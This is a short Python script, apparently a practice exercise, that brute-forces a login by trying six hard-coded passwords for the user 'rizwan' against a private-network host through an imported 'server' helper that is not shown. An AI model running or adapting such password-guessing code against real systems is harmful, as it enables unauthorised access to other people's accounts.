from server_to_bruteforce import server

host="192.168.44.73"
username="rizwan"
password_list=["123","rayan","bilu","rizwan","ashik","mujthab"]

for password in password_list:
    print(f"[+]Trying {password}....")
    try:
        if server(host, username, password):
            break
    except:
        print("Unable to connect server..")